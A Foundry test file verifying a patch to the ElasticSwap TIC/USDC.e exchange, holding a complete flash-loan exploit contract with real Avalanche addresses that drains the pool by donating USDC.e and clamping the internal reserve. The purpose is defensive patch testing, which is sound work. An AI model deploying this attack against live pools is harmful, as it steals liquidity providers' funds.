// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the ElasticSwap TIC/USDC.e Exchange (Avalanche, fork block 23,563,709).
//
// The fix (patch/src/src/contracts/Exchange.sol, line 194): removeLiquidity sizes the
// quote-token payout off internalBalances.quoteTokenReserveQty instead of
// IERC20(quoteToken).balanceOf(address(this)). The quote token never rebases, so every
// other quote-side path already uses the internal reserve; with the fix a direct
// USDC.e transfer into the pool can no longer be paid out to an LP, and the internal
// quote reserve can no longer be pushed down to ~0.
//
// test_vulnerable_drainsPool   — control: the PoC's attack on the original code
// test_patched_exploitBlocked  — same attack against the builder's patched runtime
// test_patched_*               — honest LP / swap flows still work on the patched code

interface IElasticExchange is IERC20 {
    struct InternalBalances {
        uint256 baseTokenReserveQty;
        uint256 quoteTokenReserveQty;
        uint256 kLast;
    }

    function internalBalances() external view returns (InternalBalances memory);
    function addLiquidity(
        uint256 _baseTokenQtyDesired,
        uint256 _quoteTokenQtyDesired,
        uint256 _baseTokenQtyMin,
        uint256 _quoteTokenQtyMin,
        address _liquidityTokenRecipient,
        uint256 _expirationTimestamp
    ) external;
    function removeLiquidity(
        uint256 _liquidityTokenQty,
        uint256 _baseTokenQtyMin,
        uint256 _quoteTokenQtyMin,
        address _tokenRecipient,
        uint256 _expirationTimestamp
    ) external;
    function swapQuoteTokenForBaseToken(
        uint256 _quoteTokenQty,
        uint256 _minBaseTokenQty,
        uint256 _expirationTimestamp
    ) external;
}

// The PoC's attack (test/ElasticSwap_exp.sol, ContractTest.testExploit + callbacks),
// moved into its own contract so it can run against both versions.
contract ElasticSwapPatchAttacker {
    IERC20 constant TIC = IERC20(0x75739a693459f33B1FBcC02099eea3eBCF150cBe);
    IERC20 constant USDC_E = IERC20(0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664);
    Uni_Pair_V2 constant SPair = Uni_Pair_V2(0x4CF9dC05c715812FeAD782DC98de0168029e05C8);
    Uni_Pair_V2 constant JPair = Uni_Pair_V2(0xA389f9430876455C36478DeEa9769B7Ca4E3DDB1);
    IElasticExchange constant ELP = IElasticExchange(0x4ae1Da57f2d6b2E9a23d07e264Aa2B3bBCaeD19A);

    function run() external {
        TIC.approve(address(ELP), type(uint256).max);
        USDC_E.approve(address(ELP), type(uint256).max);
        ELP.approve(address(ELP), type(uint256).max);
        SPair.swap(51_112 * 1e18, 0, address(this), new bytes(1));
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        JPair.swap(766_685 * 1e6, 0, address(this), new bytes(1));
        TIC.transfer(address(SPair), 51_624 * 1e18);
    }

    function joeCall(address, uint256, uint256, bytes calldata) external {
        uint256 TICAmount = TIC.balanceOf(address(ELP));
        uint256 USDC_EAmount = USDC_E.balanceOf(address(ELP));
        uint256 _expirationTimestamp = 1_000_000_000_000;
        ELP.addLiquidity(1e9, 0, 0, 0, address(this), _expirationTimestamp);
        ELP.addLiquidity(TICAmount, USDC_EAmount, 0, 0, address(this), _expirationTimestamp);
        USDC_E.transfer(address(ELP), USDC_E.balanceOf(address(ELP)));
        ELP.removeLiquidity(ELP.balanceOf(address(this)), 1, 1, address(this), _expirationTimestamp);
        IElasticExchange.InternalBalances memory InternalBalance = ELP.internalBalances();
        uint256 USDC_EReserve = InternalBalance.quoteTokenReserveQty;
        ELP.swapQuoteTokenForBaseToken(USDC_EReserve * 100, 1, _expirationTimestamp);
        TICAmount = TIC.balanceOf(address(this));
        USDC_EAmount = USDC_E.balanceOf(address(this));
        ELP.addLiquidity(TICAmount, USDC_EAmount, 0, 0, address(this), _expirationTimestamp);
        ELP.removeLiquidity(ELP.balanceOf(address(this)), 1, 1, address(this), _expirationTimestamp);
        USDC_E.transfer(address(JPair), 774_353 * 1e6);
    }
}

contract ElasticSwapPatchTest is Test {
    IERC20 constant TIC = IERC20(0x75739a693459f33B1FBcC02099eea3eBCF150cBe);
    IERC20 constant USDC_E = IERC20(0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664);
    IElasticExchange constant ELP = IElasticExchange(0x4ae1Da57f2d6b2E9a23d07e264Aa2B3bBCaeD19A);
    address constant TARGET = 0x4ae1Da57f2d6b2E9a23d07e264Aa2B3bBCaeD19A;
    string constant PATCHED_RUNTIME = "patch/runtime/0x4ae1da57f2d6b2e9a23d07e264aa2b3bbcaed19a.hex"; // built by build-poc-patch
    uint256 constant EXPIRY = 1_000_000_000_000;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 23_563_709);
    }

    function _applyPatch() internal {
        vm.etch(TARGET, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (ElasticSwapPatchAttacker) {
        return new ElasticSwapPatchAttacker{salt: keccak256("elasticswap-patch")}();
    }

    // ---------------------------------------------------------------- control
    function test_vulnerable_drainsPool() public {
        uint256 ticBefore = TIC.balanceOf(TARGET);
        uint256 usdcBefore = USDC_E.balanceOf(TARGET);
        ElasticSwapPatchAttacker attacker = _deployAttacker();
        attacker.run();

        uint256 profitUsdc = USDC_E.balanceOf(address(attacker));
        uint256 profitTic = TIC.balanceOf(address(attacker));
        emit log_named_decimal_uint("pool TIC before", ticBefore, 18);
        emit log_named_decimal_uint("pool TIC after", TIC.balanceOf(TARGET), 18);
        emit log_named_decimal_uint("pool USDC.e before", usdcBefore, 6);
        emit log_named_decimal_uint("pool USDC.e after", USDC_E.balanceOf(TARGET), 6);
        emit log_named_decimal_uint("attacker USDC.e profit", profitUsdc, 6);
        emit log_named_decimal_uint("attacker TIC profit", profitTic, 18);

        assertEq(profitUsdc, 187_460_625_848, "attacker keeps ~187,460.63 USDC.e");
        assertGt(profitTic, 40_000e18, "attacker keeps >40,000 TIC");
        assertLt(USDC_E.balanceOf(TARGET), usdcBefore, "pool lost USDC.e");
    }

    // ---------------------------------------------------------------- patched
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 ticBefore = TIC.balanceOf(TARGET);
        uint256 usdcBefore = USDC_E.balanceOf(TARGET);
        IElasticExchange.InternalBalances memory ibBefore = ELP.internalBalances();

        ElasticSwapPatchAttacker attacker = _deployAttacker();
        // removeLiquidity no longer pays out the donated USDC.e, so the internal quote
        // reserve stays at ~196,885 USDC.e; the exploit's swap of 100x that reserve
        // (19,688,513 USDC.e) cannot be paid for and the whole transaction reverts.
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        assertEq(TIC.balanceOf(TARGET), ticBefore, "pool TIC unchanged");
        assertEq(USDC_E.balanceOf(TARGET), usdcBefore, "pool USDC.e unchanged");
        assertEq(ELP.internalBalances().quoteTokenReserveQty, ibBefore.quoteTokenReserveQty, "internal quote reserve unchanged");
        assertEq(USDC_E.balanceOf(address(attacker)), 0, "attacker has no USDC.e");
        assertEq(TIC.balanceOf(address(attacker)), 0, "attacker has no TIC");
        emit log_named_decimal_uint("pool TIC (unchanged)", TIC.balanceOf(TARGET), 18);
        emit log_named_decimal_uint("pool USDC.e (unchanged)", USDC_E.balanceOf(TARGET), 6);
    }

    // The manipulation step on its own: mirror the pool, donate USDC.e, burn all LP.
    // Patched: the donation stays in the pool and the internal quote reserve is not
    // clamped; the LP gets back what it deposited (no donated USDC.e paid out).
    function test_patched_donationIsNotPaidOutAndReserveNotClamped() public {
        _applyPatch();
        address lp = makeAddr("lp");
        uint256 ticIn = 1_000e18;
        uint256 usdcIn = 5_000e6;
        uint256 donation = 50_000e6;
        deal(address(TIC), lp, ticIn);
        deal(address(USDC_E), lp, usdcIn + donation);

        IElasticExchange.InternalBalances memory ib0 = ELP.internalBalances();
        vm.startPrank(lp);
        TIC.approve(TARGET, type(uint256).max);
        USDC_E.approve(TARGET, type(uint256).max);
        ELP.addLiquidity(ticIn, usdcIn, 1, 1, lp, EXPIRY);
        uint256 usdcDeposited = usdcIn + donation - USDC_E.balanceOf(lp);
        USDC_E.transfer(TARGET, donation);
        uint256 usdcBeforeRemove = USDC_E.balanceOf(lp);
        ELP.removeLiquidity(ELP.balanceOf(lp), 1, 1, lp, EXPIRY);
        vm.stopPrank();

        uint256 usdcBack = USDC_E.balanceOf(lp) - usdcBeforeRemove;
        IElasticExchange.InternalBalances memory ib1 = ELP.internalBalances();
        emit log_named_decimal_uint("USDC.e deposited", usdcDeposited, 6);
        emit log_named_decimal_uint("USDC.e donated", donation, 6);
        emit log_named_decimal_uint("USDC.e returned on removeLiquidity", usdcBack, 6);
        emit log_named_decimal_uint("internal quote reserve before", ib0.quoteTokenReserveQty, 6);
        emit log_named_decimal_uint("internal quote reserve after", ib1.quoteTokenReserveQty, 6);

        assertGt(usdcDeposited, 0, "liquidity was added");
        assertLe(usdcBack, usdcDeposited, "donation is not paid out to the LP");
        assertGe(usdcBack, usdcDeposited * 999 / 1000, "LP gets its deposit back");
        assertGe(ib1.quoteTokenReserveQty, ib0.quoteTokenReserveQty, "internal quote reserve not clamped");
        assertGe(USDC_E.balanceOf(TARGET), ib1.quoteTokenReserveQty + donation, "donation stays in the pool");
    }

    // Honest flow: add liquidity, swap USDC.e for TIC at the pool price, remove liquidity.
    function test_patched_liquidityAndSwapStillWork() public {
        _applyPatch();
        address lp = makeAddr("honestLp");
        address trader = makeAddr("trader");
        deal(address(TIC), lp, 1_000e18);
        deal(address(USDC_E), lp, 5_000e6);
        deal(address(USDC_E), trader, 1_000e6);

        vm.startPrank(lp);
        TIC.approve(TARGET, type(uint256).max);
        USDC_E.approve(TARGET, type(uint256).max);
        ELP.addLiquidity(1_000e18, 5_000e6, 1, 1, lp, EXPIRY);
        vm.stopPrank();
        uint256 lpTokens = ELP.balanceOf(lp);
        assertGt(lpTokens, 0, "LP tokens minted");

        IElasticExchange.InternalBalances memory ib = ELP.internalBalances();
        vm.startPrank(trader);
        USDC_E.approve(TARGET, type(uint256).max);
        ELP.swapQuoteTokenForBaseToken(1_000e6, 1, EXPIRY);
        vm.stopPrank();
        uint256 ticOut = TIC.balanceOf(trader);
        // spot price from the internal reserves, before fees and slippage
        uint256 spotOut = 1_000e6 * ib.baseTokenReserveQty / ib.quoteTokenReserveQty;
        emit log_named_decimal_uint("TIC out for 1,000 USDC.e", ticOut, 18);
        emit log_named_decimal_uint("spot quote (no fee/slippage)", spotOut, 18);
        assertGt(ticOut, spotOut * 98 / 100, "swap pays close to the pool price");
        assertLt(ticOut, spotOut, "swap pays no more than spot");

        uint256 ticBefore = TIC.balanceOf(lp);
        uint256 usdcBefore = USDC_E.balanceOf(lp);
        vm.prank(lp);
        ELP.removeLiquidity(lpTokens, 1, 1, lp, EXPIRY);
        emit log_named_decimal_uint("LP TIC back", TIC.balanceOf(lp) - ticBefore, 18);
        emit log_named_decimal_uint("LP USDC.e back", USDC_E.balanceOf(lp) - usdcBefore, 6);
        assertGt(TIC.balanceOf(lp) - ticBefore, 0, "LP redeems TIC");
        assertGt(USDC_E.balanceOf(lp) - usdcBefore, 0, "LP redeems USDC.e");
        assertEq(ELP.balanceOf(lp), 0, "LP tokens burned");
    }
}
